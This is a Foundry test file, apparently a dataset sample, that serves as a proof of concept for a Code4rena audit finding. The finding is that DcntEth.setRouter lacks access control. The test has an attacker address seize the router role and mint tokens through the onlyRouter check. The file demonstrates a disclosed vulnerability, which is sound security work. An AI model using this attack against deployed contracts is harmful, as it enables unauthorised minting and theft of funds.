// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2024-01-decent__H1
// Bug: DcntEth.setRouter is public with no access control, so anyone can point the token at
//      an arbitrary router and later mint/burn through onlyRouter.
// Test: a non-owner attacker calls setRouter; DcntEth.router() becomes the attacker's address,
//      and the attacker can then mint via the onlyRouter gate.
pragma solidity 0.8.20;

import {Vm} from "forge-std/Vm.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {DcntEth} from "../../contracts/code4rena/2024-01-decent/H1_DcntEth/DcntEth.sol";

contract DcntEthPocTest is StdAssertions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    DcntEth token;
    address deployer = address(0xA11CE);
    address attacker = address(0xBAD);
    address fakeEndpoint = address(0xE9D);

    function setUp() public {
        vm.prank(deployer);
        token = new DcntEth(fakeEndpoint);
    }

    function test_setRouter_anyoneCanRetargetAndMint() public {
        assertEq(token.router(), address(0), "router starts unset");
        vm.prank(attacker);
        token.setRouter(attacker);
        assertEq(token.router(), attacker, "attacker retargeted router");

        // onlyRouter now admits the attacker, so they can mint arbitrarily
        vm.prank(attacker);
        token.mint(attacker, 1e18);
        assertEq(token.balanceOf(attacker), 1e18, "attacker minted via stolen router role");
    }
}
